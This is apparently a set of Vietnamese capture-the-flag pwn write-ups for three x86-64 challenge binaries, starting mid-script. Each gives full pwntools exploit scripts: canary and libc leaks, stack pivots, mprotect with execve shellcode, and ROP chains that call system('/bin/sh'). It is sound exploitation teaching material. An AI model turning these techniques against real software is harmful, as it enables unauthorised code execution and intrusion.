pop_rdi=libc.address+0x000000000010c08d
payload=b'a'*14
payload+=p64(ret)
payload+=p64(pop_rdi) + p64(next(libc.search(b'/bin/sh')))
payload+=p64(libc.sym['system'])
p.sendlineafter(b'>',b'3')
p.sendlineafter(b'>',b'0')
p.sendlineafter(b'>',b'a')
p.sendlineafter(b'>',payload)

p.sendlineafter(b'>',b'4')

p.interactive()
```

<h1 align="center">A Gift 4 AT22</h1>

# GENERAL

- Binary file: gift

- Architecture: x86-64

- Vulnerable: Buffer overflow

### Mitigation

<img width="811" height="218" alt="image" src="https://github.com/user-attachments/assets/78eccc01-f526-4014-a32d-5314f8fdbcae" />

# IDA 

<img width="748" height="315" alt="image" src="https://github.com/user-attachments/assets/f9bd87fa-a070-4342-8bd8-96317419840e" />

Chương trình trình cho phép nhập vào biến buf qua `sys_read` và in dữ liệu vừa nhập qua `sys_write`.

<br>

Xem mã dạng assembly:

<img width="567" height="520" alt="image" src="https://github.com/user-attachments/assets/f5811570-f651-4c35-8cf0-05343ed8b594" />

Sau khị gọi `sys_read` và `sys_write` thì tiếp tục đưa dữ liệu từ stack vào các thanh ghi ax, rdi, rsi, rdx rồi gọi syscall nếu ax khác 59.

# BUG DETECTION

<img width="515" height="302" alt="image" src="https://github.com/user-attachments/assets/5b9f3919-7a90-4377-b6c8-6d43ce559a80" />

Biến buf có kích thước 52 bytes trong khi `sys_read` cho phép nhập vào 0x200 bytes gây ra lỗ hổng Buffer overflow.

Từ buffer overflow, ta ghi đè được các biến lân cận trong stack và điều khiển được các thanh ghi để gọi syscall sau đó.

# EXPLOIT

Vì PIE tắt nên ta hoàn toàn có thể sử dụng trực tiếp địa chỉ binary mà không cần binary base. 

Tuy nhiên chương trình binary này rất ít gadget và không đủ để gọi system. Đồng thời cũng không có địa chỉ chứa '/bin/sh' sẵn để gọi execveat.

Thay vào đó ta có sẵn 1 lệnh gọi syscall và địa chỉ binary thì có thể thay đổi quyền vùng binary. Khi đó ta có thể thêm quyền execute vào binary và chạy shellcode trong đó.

### 1. mprotect

<img width="1047" height="67" alt="image" src="https://github.com/user-attachments/assets/b51c59f8-71a8-43c1-8993-8083c4da6bd4" />

`mprotect` là lệnh gọi syscall sẽ thay đổi quyền cho 1 vùng nhớ được truyền vào với các tham số:

 - rdi: địa chỉ vùng nhớ (căn theo page - chia hết 0x1000)

 - rsi: kích thước

 - rdx: quyền (0 1 2 4)

Địa chỉ gọi mprotect:

<img width="925" height="257" alt="image" src="https://github.com/user-attachments/assets/22ca0bb7-c57d-4aca-9134-6e4e3f31b54a" />

Lấy một địa chỉ căn page chia hết cho 0x1000. Ở đây ta chọn `0x401000` để làm tham số đưa vào mprotect.

```py
page=0x401000 
```

<img width="817" height="282" alt="image" src="https://github.com/user-attachments/assets/b64cf193-b76d-467e-8080-15a94e8c4dad" />

Lấy một địa chỉ khác trống để tí nữa thực hiện stack pivot.

```py
buf=0x401400
```

Thiết lập thanh ghi và gọi syscall:

<img width="710" height="215" alt="image" src="https://github.com/user-attachments/assets/dbdc2038-10a6-4235-8029-b5b89d969879" />

Đầu tiên cần xác địch vị trí của các biến được đưa vào thanh ghi

<img width="530" height="212" alt="Screenshot 2026-12-26 135345" src="https://github.com/user-attachments/assets/b2894b81-80f2-4a5e-83b8-0c3a7b4fc0cb" />

Payload thiết lập thanh ghi:

Đưa syscall number của mprotect vào ax:
```py
payload=b'a'*0x34
payload+=p64(0x0a)	# ax
```

Đổi quyền thành `read-write-execute`:
```py
payload=payload.ljust(0x7d,b'a')
payload+=p64(7)      # rdx
```

Kích thước 0x1000:
```py
payload=payload.ljust(0xc9,b'a')
payload+=p64(0x1000)  # rsi
```

Đưa địa chỉ binary muốn đổi quyền vào:
```py
payload=payload.ljust(0xed,b'a')
payload+=p64(page)    # rdi
```

Cuối cùng là thay đổi saved rbp để stack pivot đến phân vùng binary và quay lại hàm `_start` để thực thi:
```py
payload=payload.ljust(0x100,b'a')
payload+=p64(pos+0x100)  #saved rbp

payload+=p64(exe.sym['_start']+4)  #saved rip

p.send(payload)
```

Khi chương trình gọi syscall:

<img width="721" height="381" alt="image" src="https://github.com/user-attachments/assets/245ebf96-171b-45c4-b190-4327fc906f87" />

Lúc này các tham số `mrotect` đã được thiếp lập xong 

<img width="806" height="262" alt="image" src="https://github.com/user-attachments/assets/644f146d-d022-4df9-976c-bff31b8554bb" />

Sau khi chạy `mprotect`,  thì phân vùng binary `0x401000` trở đi đã có quyền `rwx`.

### 2. Ret2shellcode

<img width="652" height="442" alt="image" src="https://github.com/user-attachments/assets/875403d3-46da-41a4-9592-3547e79d1b56" />

Sau khi stack pivot thì rbp cùng các biến cục bộ được chuyển tới binary. 

Bây giờ nhập shellcode vào buf:
```py
payload=asm('''
	mov rax, 29400045130965551
	push rax

	mov rax, 59
	mov rdi, rsp
	xor rsi, rsi
	xor rdx, rdx
	syscall
	''', arch='amd64')
```

Rồi ghi đè địa chỉ buf vào saved rip:
```py
payload=payload.ljust(0x108,b'a')
payload+=p64(buf)	#saved rip overwrite

p.recvuntil(b'\x00')
p.send(payload)
```

Sau khi nhập payload:

<img width="932" height="506" alt="image" src="https://github.com/user-attachments/assets/4ed2764d-3322-435a-a870-4fbddfacf0eb" />

# RESULT

<img width="1907" height="505" alt="image" src="https://github.com/user-attachments/assets/d9bc6c5c-7418-4f41-b9bf-1943d989a25e" />

# Full Script:
```py
#!/usr/bin/env python3
from pwn import *
context.binary=exe=ELF('./gift',checksec=False)
p=process(exe.path)

page=0x401000

buf=0x401400

payload=b'a'*0x34
payload+=p64(0x0a)	
payload=payload.ljust(0x7d,b'a')
payload+=p64(7)
payload=payload.ljust(0xc9,b'a')
payload+=p64(0x1000)
payload=payload.ljust(0xed,b'a')
payload+=p64(page)
payload=payload.ljust(0x100,b'a')
payload+=p64(buf+0x100)
payload+=p64(exe.sym['_start']+4)
p.send(payload)

payload=asm('''
	mov rax, 29400045130965551
	push rax

	mov rax, 59
	mov rdi, rsp
	xor rsi, rsi
	xor rdx, rdx
	syscall
	''', arch='amd64')
payload=payload.ljust(0x108,b'a')
payload+=p64(buf)

p.recvuntil(b'\x00')
p.send(payload)

p.interactive()
```

<h1 align="center">A Gift for AT23 Revenge</h1>

# GENERAL

- Binary file: a_gift_for_AT23_revenge

- Architecture: x86-64

- Vulnerable: Buffer overflow

### Mitigation

<img width="951" height="211" alt="image" src="https://github.com/user-attachments/assets/464d5749-1be8-4f50-8b80-e5a9c451632e" />

# IDA

### main()

<img width="632" height="161" alt="image" src="https://github.com/user-attachments/assets/f32a6ed9-cb28-4b23-b19f-3978065b0d7a" />

Tại `main()` gọi `init()` sau đó thực thi hàm `gift()`.

### gift()

<img width="720" height="462" alt="image" src="https://github.com/user-attachments/assets/6735675d-75b7-4bdc-9679-ff1d05f552ed" />

Đầu tiên các biến cục bộ được khởi tạo.

Sau đó vòng lặp while được thiết lập với điều kiện ` v1 <= 1  `. Trong mỗi vòng lặp sẽ cho phép nhập vào 1 biến `buf` và in ra màn hình nội dung vừa nhập, sau đó `v1` tăng lên 1.

# BUG DETECTION

### gift()

<img width="797" height="465" alt="image" src="https://github.com/user-attachments/assets/2370f6b1-a5cb-492e-9b00-95e31435a4f6" />

Trong hàm `gift()` cho phép nhập vào 42 bytes trong khi biến `buf` chỉ có kích thước 24 bytes. Điều này tạo ra lỗ hổng Buffer overflow. Và nhờ vào vòng lặp while nên ta có thể khai thác lỗ hổng này 2 lần.

# EXPLOIT

Khác với bài A Gift for AT23 thì bài này chỉ cho phép nhập 42 bytes thay vì 64 bytes. Vì thế cách khai thác sẽ thay đổi 

### Leak Canary

## 1. Leak Canary

Tính offset từ buf đến canary:

<img width="791" height="497" alt="image" src="https://github.com/user-attachments/assets/6cf99bcc-c446-4270-bfb3-0ec63cccfa7a" />

Khoảng cách từ buf đến canary là 24 bytes cộng thêm ghi đè null bytes thì tổng là 25.

Gửi vào payload với 25 kí tự giống nhau để nối chuỗi tới canary.

<img width="926" height="492" alt="image" src="https://github.com/user-attachments/assets/3a691a02-bb3a-40bb-843a-186d2c19e019" />

### Script:

```py
p.sendafter(b'>',b'A'*0x19)     #payload 25 bytes 'A'
p.recvuntil(b'A'*0x19)          #lấy giá trị sau 25 bytes 'A'
canary=u64(b'\x00'+p.recv(7))  
log.info('canary: '+hex(canary))
```

Sau khi đã nối chuỗi đến canary xong thì đã leak được canary:

<img width="727" height="195" alt="image" src="https://github.com/user-attachments/assets/547f8981-f89e-4d85-9892-462c994328b9" />

## 2. Leak Stack

### 2.1 Ret2main
Cũng như bài A Gift for AT23 thì byte cuối của main luôn là a2. 

Ghi đè byte cuối của saved rip quay lại `main()` thực thi `gift()`.

<img width="937" height="202" alt="Screenshot 2026-12-28 094750" src="https://github.com/user-attachments/assets/579a69dd-e1a0-4b6c-b80e-8f37c0ff1729" />

### - Script:

Ghi đè byte a2 vào saved rip

```py
payload=b'\x00'*0x18
payload+=p64(canary)
payload+=b'\x00'*0x8
payload+=b'\xa2'
p.sendafter(b'>',payload)
```

Sau khi ghi đè:

<img width="775" height="177" alt="Screenshot 2026-12-28 094815" src="https://github.com/user-attachments/assets/a7db81db-9a63-476d-904a-e348f2f8bbe4" />

Sau khi ret thì quay lại đầu hàm `main()` thực thi.

<img width="567" height="150" alt="image" src="https://github.com/user-attachments/assets/2716cdd5-a0b7-4867-92da-440517d9a10f" />

### 2.2 Leak Stack

Xác định địa chỉ stack:

<img width="915" height="252" alt="Screenshot 2026-12-28 100050(1)" src="https://github.com/user-attachments/assets/8c0c9121-1d8f-4afe-8099-78ab4c00cfac" />

Tính offset:

<img width="851" height="402" alt="image" src="https://github.com/user-attachments/assets/6ac53fa3-3c65-47c9-92fe-a67df198d113" />

### - Script:

```py
p.sendafter(b'>',b'A'*0x20)
p.recvuntil(b'A'*0x20)
stack_leak=u64(p.recv(6)+b'\x00\x00')
log.info('stack_leak: '+hex(stack_leak))
```

Nối chuỗi đến rồi leak được stack:

<img width="732" height="182" alt="image" src="https://github.com/user-attachments/assets/f48914d7-996c-4f27-b6e7-624c0aa74597" />

## 3. Leak Libc

Trong vùng stack hiện tại không có địa chỉ libc để leak. Để tiếp tục khai thác thì cần đổi vùng stack sang chỗ khác.

### 3.1 Stack pivot

Phần khoanh vùng này là stack frame của main:

<img width="942" height="437" alt="image" src="https://github.com/user-attachments/assets/e87ccc7e-b2e8-42a7-8d72-fc716c9aaf95" />

Trong đó có địa chỉ libc để leak.

Chọn nơi để stack pivot:

<img width="936" height="422" alt="image" src="https://github.com/user-attachments/assets/7162c8eb-91ea-4b1e-96f8-d3cc674de613" />

Chọn địa chỉ này vì nằm ngay dưới là địa chỉ `main()` để làm saved rip. Lúc đó ta mới ghi đè byte cuối để return tiếp được.

### - Script: 
```py
payload=b'\x00'*0x18
payload+=p64(canary)
payload+=p64(stack_leak+0x28)	#stack pivot
payload+=b'\x19'	
p.sendafter(b'>',payload)
```

Lúc này đã ghi đè được saved rbp của gift bằng địa chỉ mà ta muốn stack pivot:

<img width="955" height="462" alt="image" src="https://github.com/user-attachments/assets/2c145b80-6056-46f0-b9d4-00917e344038" />

Sau khi leave, ret: 

<img width="822" height="227" alt="image" src="https://github.com/user-attachments/assets/21c04bd5-23c2-44f6-8cf1-d061c3698cd0" />

Lúc này rbp đã được đưa đến địa chỉ đích.

### 3.2 Leak libc

Tính offset đến địa chỉ chứa libc:

<img width="936" height="327" alt="image" src="https://github.com/user-attachments/assets/6cbde91d-de86-488f-abd5-d0121f2315e1" />

Bây giờ nối chuỗi đến leak libc

### Script:

```py
p.sendafter(b'>',b'a'*8)
p.recvuntil(b'a'*8)
ld_leak=u64(p.recv(6)+b'\x00\x00')
libc.address=ld_leak-0x2a641	#tính về libc base
log.info('ld_leak: '+hex(ld_leak))
```

Leak được libc:

<img width="710" height="137" alt="image" src="https://github.com/user-attachments/assets/0f44386c-777b-4c08-bf40-9eb0a610153c" />

## 4. Stack pivot thực thi ROPchain

Vì không gian ghi đè hạn hẹp không thể ghi đè ROPchain vào saved rip được. Vậy nên ta cần tạo sẵn ROPchain trong buffer rồi stack pivot đến đầu buffer để thực thi.

<img width="900" height="236" alt="image" src="https://github.com/user-attachments/assets/d977e006-f761-4802-8784-f82a688ba530" />

Khi ghi đè saved rbp bằng địa chỉ trước buffer thì sau 2 lần leave sẽ kéo rsp thẳng đến đầu buffer.

Vì thế cần tạo payload chứa ROPchain, ghi đè saved rbp stack pivot và ghi đè saved rip đến câu lệnh leave, ret.

### - Script:
```py
pop_rdi=libc.address+0x000000000003d61d

payload=p64(pop_rdi) + p64(next(libc.search(b'/bin/sh')))
payload+=p64(libc.sym['system'])	#ROPchain
payload+=p64(canary)
payload+=p64(stack_leak)	#stack pivot
payload+=b'\xa0'		#leave, ret 
p.sendafter(b'>',payload)
```

leave lần 1, rbp tới được trước buffer:

<img width="906" height="241" alt="image" src="https://github.com/user-attachments/assets/2211df10-ac6a-4e73-acad-a0d207836a7b" />

leave lần 2, rsp trỏ thằng vào buffer chứa ROPchain:

<img width="902" height="206" alt="Screenshot 2026-12-28 105034(1)" src="https://github.com/user-attachments/assets/0987ecb6-94b8-47ae-b617-4609582ff8aa" />

Bây giờ thì lệnh ret sẽ thực thi ROPchain và gọi system.

# RESULT

<img width="1786" height="472" alt="image" src="https://github.com/user-attachments/assets/05bc2f92-83dc-4c50-b03d-c97dcfefe665" />

# Full Script:

```py
#!/usr/bin/env python3
from pwn import *
exe = ELF("./a_gift_for_AT23_revenge_patched",checksec=False)
libc = ELF("./libc.so.6",checksec=False)
ld = ELF("./ld-2.44.so",checksec=False)

context.binary = exe

p=process(exe.path)

#LEAK CANARY
p.sendafter(b'>',b'A'*0x19)
p.recvuntil(b'A'*0x19)
canary=u64(b'\x00'+p.recv(7))
log.info('canary: '+hex(canary))

payload=b'\x00'*0x18
payload+=p64(canary)
payload+=b'\x00'*0x8
payload+=b'\xa2'
p.sendafter(b'>',payload)

p.sendafter(b'>',b'A'*0x20)
p.recvuntil(b'A'*0x20)
stack_leak=u64(p.recv(6)+b'\x00\x00')
log.info('stack_leak: '+hex(stack_leak))

payload=b'\x00'*0x18
payload+=p64(canary)
payload+=p64(stack_leak+0x28)
payload+=b'\x19'
p.sendafter(b'>',payload)

p.sendafter(b'>',b'a'*8)
p.recvuntil(b'a'*8)
ld_leak=u64(p.recv(6)+b'\x00\x00')
libc.address=ld_leak-0x2a641
log.info('ld_leak: '+hex(ld_leak))

pop_rdi=libc.address+0x000000000003d61d

payload=p64(pop_rdi) + p64(next(libc.search(b'/bin/sh')))
payload+=p64(libc.sym['system'])
payload+=p64(canary)
payload+=p64(stack_leak)
payload+=b'\xa0'
p.sendafter(b'>',payload)

p.interactive()
```

<h1 align="center">TRÀN BỘ ĐỆM</h1>

# GENERAL

- Binary file: chall

- Architecture: x86-64

- Vulnerable: Buffer overflow

### Mitigation

<img width="880" height="235" alt="image" src="https://github.com/user-attachments/assets/609237ee-5823-4aa0-b7f8-f3d523991ba3" />

# IDA

### main()

<img width="1097" height="726" alt="image" src="https://github.com/user-attachments/assets/f15a128b-ea78-42ff-ae81-52333f21c8fb" />

Tại hàm main() có khởi tạo vòng lặp while vô tận và cho người dùng nhập để chuyển hướng đến các hàm tương ứng.

Tại đây chỉ có 2 hàm đáng chú ý:

### 1. register_candidate()

<img width="956" height="545" alt="image" src="https://github.com/user-attachments/assets/cc42e8fe-61c6-403f-8b11-366f1b14179b" />

Hàm cho phép nhập vào các biến trong struct `candidate_0`.

Trong đó có `candidate_0.registered` được chỉnh thành 1. Đánh dấu tài khoản đã được tạo.

### 4. submit_application()

<img width="707" height="465" alt="image" src="https://github.com/user-attachments/assets/cd47ba84-c9af-4277-8a39-a8f5f3cd662d" />

Đầu tiên hàm `require_registration()` được gọi để kiểm tra xem tài khoản được tạo hay chưa, rồi thì thực thi tiếp.

Sau đó kiểm tra tiếp nếu hàm này đã được gọi lần nào chưa để đảm bảo chỉ gọi được 1 lần.

Cuối cùng là nhập vào biến biến note qua hàm read nếu đây là lần gọi hàm đầu tiên.

Sau ddos
# BUG DETECTION

### submit_application()

<img width="837" height="465" alt="image" src="https://github.com/user-attachments/assets/64e78587-5457-40d6-9549-be68138e571c" />

Tại hàm này có lệnh gọi read cho người dùng nhập 128 bytes vào biến note[64] tạo ra lỗ hổng buffer overflow.

# EXPLOIT

Đầu tiên tạo script để tạo sẵn tài khoản:

```py
p.sendlineafter(b'choice>',b'1')
p.sendlineafter(b'name>',b'a'*63)
p.sendlineafter(b'ID>',b'b'*31)
p.sendlineafter(b'>',str(2).encode())
```

Tìm các gadget cần thiết để khai thác:

<img width="567" height="137" alt="image" src="https://github.com/user-attachments/assets/2662f542-4fb9-48b6-8491-965f8631cef4" />



### 1. Leak Libc

Bây giờ chúng ta có gadget `pop rdi` và PIE tắt nên có thể gọi hàm với tham số đầu điều khiển được.

Nếu muốn leak libc thì ta chỉ cần gọi hàm `printf` với tham số đầu là vùng nhớ chứa địa chỉ libc bất kì. Có thể lấy trong bảng GOT.

Bây giờ xem trong stack để tính offset đến saved rbp:

<img width="944" height="577" alt="image" src="https://github.com/user-attachments/assets/e90c8ad1-e0dc-4915-9040-79bad654db33" />

Trong lúc ta ghi đè saved rip thì chắc chắn sẽ phải ghi đè cả saved rbp. Ghi vào saved rbp địa chỉ hợp lệ với quyền `rw-` để sau khi leak libc thì stack pivot đến đó.

Script:

Lấy offset các gadget:

```py
pop_rdi=0x0000000000401186	# gadget
ret=0x000000000040101a
```

Leak libc bằng hàm printf rồi quay lại `submit_application()` gọi read buffer overflow lần 2:

```py
payload=b'A'*80
payload+=p64(exe.sym['review_records']+0x600)
payload+=p64(pop_rdi) + p64(exe.got['__isoc99_scanf'])
payload+=p64(ret)
payload+=p64(exe.sym['printf'])
payload+=p64(exe.sym['submit_application']+90)
p.sendlineafter(b'choice>',b'4')
p.sendafter(b'note>',payload)

p.recvuntil(b'review.\n')
libc_leak=u64(p.recv(6)+b'\x00\x00')
libc.address=libc_leak-libc.sym['__isoc99_scanf']
print(hex(libc.address))
```

Chuỗi ROPchain được thiết lập:

<img width="942" height="376" alt="image" src="https://github.com/user-attachments/assets/4e7db403-eade-4f4a-8b8d-7f5e4bf316c6" />

Tính được Libc base:

<img width="483" height="145" alt="image" src="https://github.com/user-attachments/assets/f9384116-310a-4a91-8ced-8e43706967d1" />

### 2. ROPchain system

<img width="951" height="386" alt="image" src="https://github.com/user-attachments/assets/d3cedb9b-9ed9-4483-a890-9d4085b127b3" />

Sau khi xong hàm `printf` thì chương trình chuyển hướng thực thi read lần 2.

Bây giờ đã có libc base thì nhập ROPchain gọi system('/bin/sh') là xong.

```py
payload=b'A'*80
payload+=p64(exe.sym['review_records']+0x600)
payload+=p64(pop_rdi) + p64(next(libc.search(b'/bin/sh')))
payload+=p64(ret)
payload+=p64(libc.sym['system'])
p.send(payload)
```

Sau khi leave thì rsp bị đưa đến stack chứa ROPchain:

<img width="945" height="517" alt="image" src="https://github.com/user-attachments/assets/bc445fe2-3687-4f44-98f3-207405182371" />

# RESULT

<img width="1901" height="287" alt="image" src="https://github.com/user-attachments/assets/f006e4f7-cb09-4363-89c6-66aed2dd1a61" />

# Full Script:

```py
#!/usr/bin/env python3
from pwn import *
exe = ELF("./chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-2.39.so")

context.binary = exe

p=process(exe.path)

p.sendlineafter(b'choice>',b'1')
p.sendlineafter(b'name>',b'a'*63)
p.sendlineafter(b'ID>',b'b'*31)
p.sendlineafter(b'>',str(2).encode())

pop_rdi=0x0000000000401186
ret=0x000000000040101a

payload=b'A'*80
payload+=p64(exe.sym['review_records']+0x600)
payload+=p64(pop_rdi) + p64(exe.got['__isoc99_scanf'])
payload+=p64(ret)
payload+=p64(exe.sym['printf'])
payload+=p64(exe.sym['submit_application']+90)
p.sendlineafter(b'choice>',b'4')
p.sendafter(b'note>',payload)
p.recvuntil(b'review.\n')
libc_leak=u64(p.recv(6)+b'\x00\x00')
libc.address=libc_leak-libc.sym['__isoc99_scanf']
print(hex(libc.address))

payload=b'A'*80
payload+=p64(exe.sym['review_records']+0x600)
payload+=p64(pop_rdi) + p64(next(libc.search(b'/bin/sh')))
payload+=p64(ret)
payload+=p64(libc.sym['system'])
p.send(payload)

p.interactive()
```



